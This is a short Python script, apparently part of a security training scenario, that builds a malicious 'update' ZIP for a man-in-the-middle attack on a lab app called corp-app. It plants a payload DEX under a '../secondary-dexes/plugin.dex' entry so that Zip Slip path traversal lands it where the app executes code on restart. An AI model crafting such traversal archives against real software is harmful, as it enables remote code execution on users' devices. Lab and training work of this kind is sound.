#!/usr/bin/env python3
"""
Builds the malicious "update" ZIP that mitm_inject.py serves for
every request matching "/update/" (stages 1-2).

The ZIP mixes:
  - A harmless entry ("version.txt"), the kind of thing a real update
    package would contain. corp-app's UpdateChecker extracts entries
    into its quarantine directory using the entry name as-is, so this
    one stays exactly where it is meant to: quarantined, never
    executed.
  - The actual payload, under an entry name starting with "../" -
    corp-app's extraction code does not sanitize that, so instead of
    landing in the quarantine directory it escapes one level up and
    lands directly inside secondary-dexes/, the one directory
    corp-app's PluginLoader treats as code and executes on every
    restart (stage 3).

This mirrors the real vulnerability class the scenario is built
around (CWE-22, "Zip Slip") rather than taking any shortcut that
would make the ZIP itself look suspicious (e.g. naming the entry
"plugin.dex" directly with no traversal at all).

Run once, at base_config time (classes2.dex has no per-instance data
in it, so the same ZIP is baked into the base image and cloned as-is
for every instance - see base_config.yml).
"""
import zipfile

DEX_PATH = "/opt/attacker-tools/classes2.dex"
ZIP_PATH = "/opt/attacker-tools/update_package.zip"

with zipfile.ZipFile(ZIP_PATH, "w", zipfile.ZIP_DEFLATED) as zf:
    zf.writestr("version.txt", "2.1.0\n")
    with open(DEX_PATH, "rb") as f:
        # Escapes corp-app's quarantine directory by one level,
        # landing in secondary-dexes/plugin.dex.
        zf.writestr("../secondary-dexes/plugin.dex", f.read())

print(f"wrote {ZIP_PATH}")
